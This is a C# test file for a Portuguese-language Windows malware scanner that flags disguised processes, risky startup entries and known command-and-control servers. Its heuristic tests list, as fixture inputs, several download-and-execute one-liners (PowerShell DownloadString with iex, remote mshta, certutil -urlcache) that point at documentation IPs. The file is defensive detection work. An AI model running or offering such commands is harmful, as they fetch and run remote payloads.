using System.IO.Compression;
using System.Net;
using System.Text;
using CataCarnica.Core.Scanning;
using CataCarnica.Core.Scanning.Programas;
using CataCarnica.Core.Scanning.Proprio;

namespace CataCarnica.Tests;

/// <summary>Proteção com programas abertos, instalados e inicialização (estados.md §2b). Dados inventados; IPs de documentação (RFC 5737).</summary>
public class ProtecaoProgramasTests
{
    private static readonly AmbientePastas Pastas = new(
        @"C:\Windows", @"C:\Users\Dev", @"C:\Users\Dev\AppData\Local\Temp", @"C:\Users\Dev\AppData\Roaming", @"C:\Users\Dev\AppData\Local",
        @"C:\Users\Dev\Downloads", @"C:\ProgramData", @"C:\Users\Public", @"C:\Program Files", @"C:\Program Files (x86)");

    private static readonly string HashA = new('a', 64);
    private static readonly string HashB = new('b', 64);

    private static AnaliseExe Exe(string caminho, EstadoItem estado = EstadoItem.SemDeteccaoLocal, EstadoAssinatura sig = EstadoAssinatura.SemAssinatura, string? sha = null, params string[] impressoes) =>
        new(caminho, sha ?? HashA, estado, estado == EstadoItem.Suspeito ? "Tenta se injetar em outros programas." : null, estado == EstadoItem.DeteccaoLocal ? "MalwareBazaar" : null, sig,
            sig == EstadoAssinatura.Valida ? "Empresa Exemplo" : null, impressoes);

    private static AnalisadorProgramas Analisador(ListaServidores? s = null, ListaCertificados? c = null, Func<string, bool>? ignorado = null) =>
        new(Pastas, s ?? ListaServidores.Vazia, c ?? ListaCertificados.Vazia, ignorado ?? (_ => false));

    [Fact]
    public void Comando_le_exe_com_e_sem_aspas_e_alvo_do_rundll32()
    {
        Assert.Equal(@"C:\Program Files\App\app.exe", ComandoWin.Ler("\"C:\\Program Files\\App\\app.exe\" --tray").Exe);
        var sem = ComandoWin.Ler(@"C:\Program Files\App\app.exe --tray", existe: c => c == @"C:\Program Files\App\app.exe");
        Assert.Equal(@"C:\Program Files\App\app.exe", sem.Exe);
        Assert.Equal("--tray", sem.Argumentos);
        Assert.Equal(@"C:\Users\Dev\AppData\Roaming\x\y.dll", ComandoWin.Ler(@"rundll32.exe C:\Users\Dev\AppData\Roaming\x\y.dll,Inicio").Alvo);
        Assert.Equal(@"C:\Users\Dev\AppData\Roaming\s.vbs", ComandoWin.Ler(@"wscript.exe //B ""C:\Users\Dev\AppData\Roaming\s.vbs""").Alvo);
        Assert.Null(ComandoWin.Ler("  ").Exe);
    }

    [Theory]
    [InlineData("powershell.exe -w hidden -enc SQBFAFgA", true)]
    [InlineData("powershell -c \"iex (New-Object Net.WebClient).DownloadString('http://203.0.113.5/a')\"", true)]
    [InlineData("mshta.exe https://198.51.100.7/x.hta", true)]
    [InlineData("certutil -urlcache -f http://203.0.113.9/a.exe a.exe", true)]
    [InlineData("\"C:\\Program Files\\Steam\\steam.exe\" -silent", false)]
    [InlineData("powershell.exe -File C:\\Scripts\\backup.ps1", false)]
    public void Heuristica_de_comando(string cmd, bool suspeito) => Assert.Equal(suspeito, HeuristicaComando.Avaliar(cmd) is not null);

    [Fact]
    public void Nome_do_windows_fora_do_lugar_e_imitacao()
    {
        Assert.Null(NomesDoWindows.Disfarce(@"C:\Windows\System32\svchost.exe", @"C:\Windows", true));
        Assert.Null(NomesDoWindows.Disfarce(@"C:\Windows\explorer.exe", @"C:\Windows", true));
        Assert.Contains("fora da pasta do Windows", NomesDoWindows.Disfarce(@"C:\Users\Dev\AppData\Roaming\Microsoft\svchost.exe", @"C:\Windows", false));
        Assert.Contains("imita", NomesDoWindows.Disfarce(@"C:\Users\Dev\AppData\Roaming\svch0st.exe", @"C:\Windows", false));
        Assert.Null(NomesDoWindows.Disfarce(@"C:\Users\Dev\AppData\Roaming\svch0st.exe", @"C:\Windows", true)); // assinado: não acusa imitação
        Assert.Null(NomesDoWindows.Disfarce(@"C:\Games\valorant.exe", @"C:\Windows", false));
    }

    [Fact]
    public void Pastas_arriscadas_e_onde_fica()
    {
        Assert.Equal("pasta de arquivos temporários", Pastas.PastaArriscada(@"C:\Users\Dev\AppData\Local\Temp\x\a.exe"));
        Assert.Equal("Downloads", Pastas.PastaArriscada(@"C:\Users\Dev\Downloads\a.exe"));
        Assert.Null(Pastas.PastaArriscada(@"C:\Users\Dev\AppData\Local\Programs\App\app.exe"));
        Assert.Null(Pastas.PastaArriscada(@"C:\Program Files\App\app.exe"));
        Assert.Equal(@"AppData\Roaming\SysHelper", Pastas.Onde(@"C:\Users\Dev\AppData\Roaming\SysHelper\upd.exe"));
        Assert.Equal(@"C:\Program Files\App", Pastas.Onde(@"C:\Program Files\App\app.exe"));
    }

    [Fact]
    public void Programas_indesejados_pelo_nome_ou_editor()
    {
        Assert.NotNull(ProgramasIndesejados.Procurar("Wave Browser", "Wavesor Software"));
        Assert.NotNull(ProgramasIndesejados.Procurar("Algum app", "OneLaunch Technologies"));
        Assert.Contains("pirata", ProgramasIndesejados.Procurar("KMSpico 10.2"));
        Assert.Null(ProgramasIndesejados.Procurar("Steam", "Valve Corporation"));
    }

    [Fact]
    public void Processo_na_lista_conectado_a_servidor_e_disfarcado_vira_virus()
    {
        var caminho = @"C:\Users\Dev\AppData\Roaming\Microsoft\Windows\svchost.exe";
        var servidores = new ListaServidores([new("203.0.113.10:4782", "XWorm")]);
        var procs = new[]
        {
            new ProcessoAberto(100, "svchost", caminho, false, 2, ["[::ffff:203.0.113.10]:4782"]),
            new ProcessoAberto(101, "svchost", caminho, false, 1, []),
            new ProcessoAberto(200, "Discord", @"C:\Users\Dev\AppData\Local\Discord\app-1\Discord.exe", true, 3, ["198.51.100.1:443"]),
        };
        var r = Analisador(servidores).Processos(procs, c => c.Contains("Discord", StringComparison.Ordinal) ? Exe(c, sig: EstadoAssinatura.Valida) : Exe(c, EstadoItem.DeteccaoLocal));
        var a = Assert.Single(r);
        Assert.Equal(GravidadeAchado.Virus, a.Gravidade);
        Assert.Equal([100, 101], a.Pids);
        Assert.True(a.NomeDoWindows);
        Assert.Contains("lista de vírus do MalwareBazaar", a.Frase);
        Assert.Contains("servidor de vírus conhecido (XWorm)", a.Frase);
        Assert.Equal(@"AppData\Roaming\Microsoft\Windows", a.Onde);
    }

    [Fact]
    public void Sem_assinatura_em_pasta_arriscada_fraco_e_minerador_forte()
    {
        var fraco = new ProcessoAberto(1, "trainer", @"C:\Users\Dev\Downloads\Trainers\trainer.exe", true, 1, []);
        var minerador = new ProcessoAberto(2, "WindowsUpdateHelper", @"C:\Users\Dev\AppData\Local\Temp\wuh\WindowsUpdateHelper.exe", false, 38, []);
        var programa = new ProcessoAberto(3, "app", @"C:\Program Files\App\app.exe", true, 50, []); // sem assinatura, mas lugar normal
        var r = Analisador().Processos([fraco, minerador, programa], c => Exe(c));
        Assert.Equal(2, r.Count);
        Assert.True(r.Single(x => x.Nome == "trainer.exe").Fraco);
        var m = r.Single(x => x.Nome == "WindowsUpdateHelper.exe");
        Assert.False(m.Fraco);
        Assert.Contains("38% do processador", m.Frase);
    }

    [Fact]
    public void Certificado_usado_por_virus_e_ignorados()
    {
        var c = new ListaCertificados(["AB:CD:EF:01:23:45:67:89"]);
        var p = new ProcessoAberto(1, "x", @"C:\Program Files\X\x.exe", true, 0, []);
        var r = Analisador(c: c).Processos([p], cam => Exe(cam, sig: EstadoAssinatura.Valida, impressoes: "abcdef0123456789"));
        Assert.Equal(GravidadeAchado.Virus, Assert.Single(r).Gravidade);

        var chave = AnalisadorProgramas.ChavePrograma(HashA, p.Caminho!);
        Assert.Empty(Analisador(c: c, ignorado: k => k == chave).Processos([p], cam => Exe(cam, sig: EstadoAssinatura.Valida, impressoes: "abcdef0123456789")));
        // Ignorado pelo hash: se o arquivo mudar (outro hash), volta a avisar.
        Assert.Single(Analisador(c: c, ignorado: k => k == chave).Processos([p], cam => Exe(cam, sig: EstadoAssinatura.Valida, sha: HashB, impressoes: "abcdef0123456789")));
    }

    [Fact]
    public void Inicializacao_e_instalados()
    {
        var itens = new[]
        {
            new ItemInicializacao("tarefa|\\SysHelperUpdate", TipoInicializacao.Tarefa, "SysHelperUpdate", @"C:\Users\Dev\AppData\Roaming\SysHelper\upd.exe --silent", @"C:\Users\Dev\AppData\Roaming\SysHelper\upd.exe", "\\SysHelperUpdate"),
            new ItemInicializacao("reg|HKCU|Run|Wave", TipoInicializacao.Registro, "Wavesor SWUpdater", @"C:\Program Files\Wave\up.exe", @"C:\Program Files\Wave\up.exe", @"HKCU\Run", "Wave"),
            new ItemInicializacao("reg|HKCU|Run|Ps", TipoInicializacao.Registro, "Atualizador", "powershell -enc SQBFAFgA", null, @"HKCU\Run", "Ps"),
            new ItemInicializacao("reg|HKCU|Run|Steam", TipoInicializacao.Registro, "Steam", @"""C:\Program Files (x86)\Steam\steam.exe"" -silent", @"C:\Program Files (x86)\Steam\steam.exe", @"HKCU\Run", "Steam"),
        };
        var r = Analisador().Inicializacao(itens, c => c.Contains("Steam", StringComparison.Ordinal) ? Exe(c, sig: EstadoAssinatura.Valida) : Exe(c));
        Assert.Equal(3, r.Count);
        var tarefa = r.Single(a => a.Nome == "Tarefa agendada \"SysHelperUpdate\"");
        Assert.True(tarefa.Fraco);
        Assert.Equal(@"Abre AppData\Roaming\SysHelper\upd.exe", tarefa.Onde);
        Assert.Equal(GravidadeAchado.Indesejado, r.Single(a => a.Nome.StartsWith("Wavesor", StringComparison.Ordinal)).Gravidade);
        Assert.Contains("codificado", r.Single(a => a.Nome == "Atualizador").Frase);

        var inst = Analisador().Instalados([
            new ProgramaInstalado("HKCU|Wave", "Wave Browser", "Wavesor Software", @"C:\Users\Dev\AppData\Local\WaveBrowser", "x", true),
            new ProgramaInstalado("HKLM64|PCAS", "PC App Store - Programas e Jogos Grátis Para Windows (Atualização Automática)", null, null, "y", false),
            new ProgramaInstalado("HKLM64|Steam", "Steam", "Valve Corporation", @"C:\Program Files (x86)\Steam", "z", false),
        ]);
        Assert.Equal(2, inst.Count);
        Assert.Equal("Instalado na sua pasta de usuário · Wavesor Software", inst[0].Onde);
        Assert.Equal("Instalado no PC · Editor desconhecido", inst[1].Onde);
    }

    [Fact]
    public void VirusTotal_limpo_tira_fraco_e_acusacoes_somam()
    {
        var fraco = new AchadoPrograma(TipoAlvo.ProgramaAberto, "k", "t.exe", "Downloads", GravidadeAchado.Suspeito, "Sem assinatura e aberto da Downloads.", "c", HashA, [], Fraco: true);
        Assert.Null(AnalisadorProgramas.ComVirusTotal(fraco, 0, 72));
        var nove = AnalisadorProgramas.ComVirusTotal(fraco, 9, 72)!;
        Assert.Equal(GravidadeAchado.Virus, nove.Gravidade);
        Assert.Contains("9 de 72 antivírus acusam", nove.Frase);
        var forte = fraco with { Fraco = false };
        Assert.Contains("nenhum de 72", AnalisadorProgramas.ComVirusTotal(forte, 0, 72)!.Frase);
        Assert.Equal(GravidadeAchado.Suspeito, AnalisadorProgramas.ComVirusTotal(forte, 2, 72)!.Gravidade);
    }

    private const string CsvThreatFox =
        "################################\n" +
        "# ThreatFox IOCs: recent - CSV format\n" +
        "# \"first_seen_utc\",\"ioc_id\",\"ioc_value\",\"ioc_type\",\"threat_type\",\"fk_malware\",\"malware_alias\",\"malware_printable\",\"last_seen_utc\",\"confidence_level\"\n" +
        "\"2026-12-01 10:00:00\", \"1\", \"203.0.113.10:4782\", \"ip:port\", \"botnet_cc\", \"win.xworm\", \"None\", \"XWorm\", \"\", \"100\"\n" +
        "\"2026-12-01 10:01:00\", \"2\", \"exemplo.invalid\", \"domain\", \"botnet_cc\", \"win.x\", \"None\", \"X\", \"\", \"50\"\n" +
        "\"2026-12-01 10:02:00\", \"3\", \"cccccccccccccccccccccccccccccccccccccccccccccccccccccccccccccccc\", \"sha256_hash\", \"payload\", \"win.y\", \"None\", \"Y\", \"\", \"75\"\n";

    [Fact]
    public void Le_csv_do_ThreatFox_e_de_certificados()
    {
        var tf = LeitoresAbuse.LerThreatFox(new StringReader(CsvThreatFox));
        Assert.Equal("XWorm", tf.Servidores["203.0.113.10:4782"]);
        Assert.Single(tf.Hashes);
        Assert.Equal(3, tf.Linhas);

        var cscb = "# \"first_seen_utc\",\"serial_number\",\"thumbprint\",\"thumbprint_algorithm\",\"subject_cn\"\n" +
                   "\"2026-01-01\",\"0a1b2c3d4e5f\",\"" + new string('d', 64) + "\",\"sha256\",\"Empresa, Ltda\"\n";
        var certs = LeitoresAbuse.LerCertificados(new StringReader(cscb));
        Assert.Contains("0a1b2c3d4e5f", certs);
        Assert.Contains(new string('d', 64), certs);
        Assert.DoesNotContain("sha256", certs);
    }

    [Fact]
    public async Task Ignorados_salvam_e_voltam()
    {
        using var t = new PastaTemporaria();
        var arq = Path.Combine(t.Caminho, "ignorados.json");
        var l = new ListaIgnorados(arq);
        await l.AdicionarAsync(new ItemIgnorado(TipoAlvo.ProgramaAberto, "exe|" + HashA, "trainer.exe", "Downloads", DateTimeOffset.Now));
        var outra = new ListaIgnorados(arq);
        await outra.CarregarAsync();
        Assert.True(outra.Contem("EXE|" + HashA.ToUpperInvariant()));
        await outra.RemoverAsync("exe|" + HashA);
        Assert.Empty(outra.Itens);
    }

    private const string RepoListas = "gustadimas/catacarnica-releases";

    private static byte[] PacoteCompleto(Hash256[] mb, Hash256[] tf, string servidores, string certs, string gerado)
    {
        using var t = new PastaTemporaria();
        FormatoCcb.Gravar(Path.Combine(t.Caminho, "mb.ccb"), MesclaHashes.OrdenarUnicos(mb), DateTimeOffset.UtcNow, DateTimeOffset.UtcNow);
        FormatoCcb.Gravar(Path.Combine(t.Caminho, "tf.ccb"), MesclaHashes.OrdenarUnicos(tf), DateTimeOffset.UtcNow, DateTimeOffset.UtcNow);
        using var ms = new MemoryStream();
        using (var z = new ZipArchive(ms, ZipArchiveMode.Create, true))
        {
            z.CreateEntryFromFile(Path.Combine(t.Caminho, "mb.ccb"), "mb-sha256.ccb");
            z.CreateEntryFromFile(Path.Combine(t.Caminho, "tf.ccb"), "tf-sha256.ccb");
            Escrever(z, "tf-servidores.txt", servidores);
            Escrever(z, "mb-certificados.txt", certs);
            Escrever(z, "manifesto.json", $$"""{ "gerado": "{{gerado}}" }""");
        }

        return ms.ToArray();
    }

    private static void Escrever(ZipArchive z, string nome, string texto)
    {
        using var w = new StreamWriter(z.CreateEntry(nome).Open());
        w.Write(texto);
    }

    private static Hash256 H(string hex) => Hash256.TentarHex(hex, out var h) ? h : default;

    private static string ReleaseListas() => $$"""
        { "tag_name": "listas", "prerelease": true, "assets": [
          { "name": "manifesto.json", "size": 10, "url": "https://api.github.com/repos/{{RepoListas}}/releases/assets/1" },
          { "name": "listas.zip", "size": 0, "url": "https://api.github.com/repos/{{RepoListas}}/releases/assets/2" },
          { "name": "novidades.zip", "size": 0, "url": "https://api.github.com/repos/{{RepoListas}}/releases/assets/3" } ] }
        """;

    [Fact]
    public async Task Baixa_a_lista_pronta_completa_e_depois_so_as_novidades()
    {
        using var t = new PastaTemporaria();
        var pasta = Path.Combine(t.Caminho, "bases");
        using var bases = new ColecaoBasesHashes(pasta);
        var hashC = new string('c', 64);
        var respostas = new Dictionary<string, byte[]>
        {
            [$"/repos/{RepoListas}/releases/tags/listas"] = Encoding.UTF8.GetBytes(ReleaseListas()),
            [$"/repos/{RepoListas}/releases/assets/1"] = Encoding.UTF8.GetBytes("""{ "gerado": "2026-12-02T05:20:00Z" }"""),
            [$"/repos/{RepoListas}/releases/assets/2"] = PacoteCompleto([H(HashA)], [H(HashB)], "203.0.113.10:4782\tXWorm\n", new string('e', 40) + "\n", "2026-12-02T05:20:00Z"),
            [$"/repos/{RepoListas}/releases/assets/3"] = Zip("mb-novos.txt", hashC + "\n"),
        };
        var srv = new Servidor(respostas);
        using var http = new HttpClient(srv);
        var repo = new CataCarnica.Core.Atualizacao.RepositorioVersoes(http, RepoListas, () => "leitura");
        var relogio = new RelogioFixo(new DateTimeOffset(2026, 12, 2, 12, 0, 0, TimeSpan.Zero));
        using (var a = new AtualizadorListas(pasta, bases, repo, relogio))
        {
            await a.CarregarAsync();
            Assert.True(a.Vencida(relogio.Agora));
            var r = await a.AtualizarAsync(false, null, CancellationToken.None);
            Assert.True(r.Sucesso, r.Mensagem);
            Assert.NotNull(bases.Procurar(H(HashA)));
            Assert.Equal(ColecaoBasesHashes.FonteThreatFox, bases.Procurar(H(HashB))?.Fonte);
            Assert.Equal("XWorm", a.Servidores.Procurar("203.0.113.10:4782"));
            Assert.True(a.Certificados.Contem([new string('e', 40)]));
            Assert.Contains("/assets/2", string.Join(" ", srv.Caminhos));

            // Mesma lista no GitHub: nada é baixado de novo.
            srv.Caminhos.Clear();
            Assert.True((await a.AtualizarAsync(false, null, CancellationToken.None)).Sucesso);
            Assert.DoesNotContain(srv.Caminhos, c => c.EndsWith("/assets/2", StringComparison.Ordinal) || c.EndsWith("/assets/3", StringComparison.Ordinal));
        }

        // Dia seguinte: lista nova no GitHub, base local recente -> só as novidades.
        respostas[$"/repos/{RepoListas}/releases/assets/1"] = Encoding.UTF8.GetBytes("""{ "gerado": "2026-12-03T05:20:00Z" }""");
        relogio.Agora = relogio.Agora.AddDays(1);
        srv.Caminhos.Clear();
        using var b = new AtualizadorListas(pasta, bases, repo, relogio);
        await b.CarregarAsync();
        Assert.True((await b.AtualizarAsync(false, null, CancellationToken.None)).Sucesso);
        Assert.Contains(srv.Caminhos, c => c.EndsWith("/assets/3", StringComparison.Ordinal));
        Assert.NotNull(bases.Procurar(H(hashC)));
        Assert.NotNull(bases.Procurar(H(HashA)));
        Assert.Equal("XWorm", b.Servidores.Procurar("203.0.113.10:4782"));
    }

    [Fact]
    public async Task Sem_internet_ou_acesso_recusado_nao_apaga_nada()
    {
        using var t = new PastaTemporaria();
        using var bases = new ColecaoBasesHashes(t.Caminho);
        using var http = new HttpClient(new Servidor([], codigo: HttpStatusCode.Unauthorized));
        using var a = new AtualizadorListas(t.Caminho, bases, new CataCarnica.Core.Atualizacao.RepositorioVersoes(http, RepoListas, () => "x"), new RelogioFixo(DateTimeOffset.Now));
        await a.CarregarAsync();
        var r = await a.AtualizarAsync(false, null, CancellationToken.None);
        Assert.False(r.Sucesso);
        Assert.Contains("acesso", r.Mensagem, StringComparison.Ordinal);
        Assert.NotNull(a.Estado.UltimoErro);
    }

    [Fact]
    public void Cache_pula_o_que_nao_mudou_e_descarta_com_regras_novas()
    {
        using var t = new PastaTemporaria();
        var arq = Path.Combine(t.Caminho, "cache.bin");
        var c = new CacheVerificacao("regras-1");
        c.Guardar(@"C:\Jogos\a.exe", 100, 5, H(HashA));
        c.Salvar(arq);
        var lido = CacheVerificacao.Carregar(arq, "regras-1");
        Assert.True(lido.Inalterado(@"c:\jogos\A.EXE", 100, 5, out var sha));
        Assert.Equal(H(HashA), sha);
        Assert.False(lido.Inalterado(@"C:\Jogos\a.exe", 101, 5, out _));
        Assert.Equal(0, CacheVerificacao.Carregar(arq, "regras-2").Quantidade);
        Assert.True(TiposQueRodam.PodeRodar(@"C:\x\setup.EXE"));
        Assert.False(TiposQueRodam.PodeRodar(@"C:\x\foto.jpg"));
    }

    private static byte[] Zip(string nome, string conteudo)
    {
        using var ms = new MemoryStream();
        using (var z = new ZipArchive(ms, ZipArchiveMode.Create, true))
        {
            using var w = new StreamWriter(z.CreateEntry(nome).Open());
            w.Write(conteudo);
        }

        return ms.ToArray();
    }

    private sealed class Servidor(Dictionary<string, byte[]> respostas, HttpStatusCode codigo = HttpStatusCode.OK) : HttpMessageHandler
    {
        public List<string> Caminhos { get; } = [];

        protected override Task<HttpResponseMessage> SendAsync(HttpRequestMessage request, CancellationToken cancellationToken)
        {
            if (codigo != HttpStatusCode.OK)
            {
                return Task.FromResult(new HttpResponseMessage(codigo));
            }

            var u = request.RequestUri!;
            Caminhos.Add(u.AbsolutePath);
            var b = respostas.GetValueOrDefault(u.AbsolutePath);
            return Task.FromResult(b is null ? new HttpResponseMessage(HttpStatusCode.NotFound) : new HttpResponseMessage(HttpStatusCode.OK) { Content = new ByteArrayContent(b) });
        }
    }
}
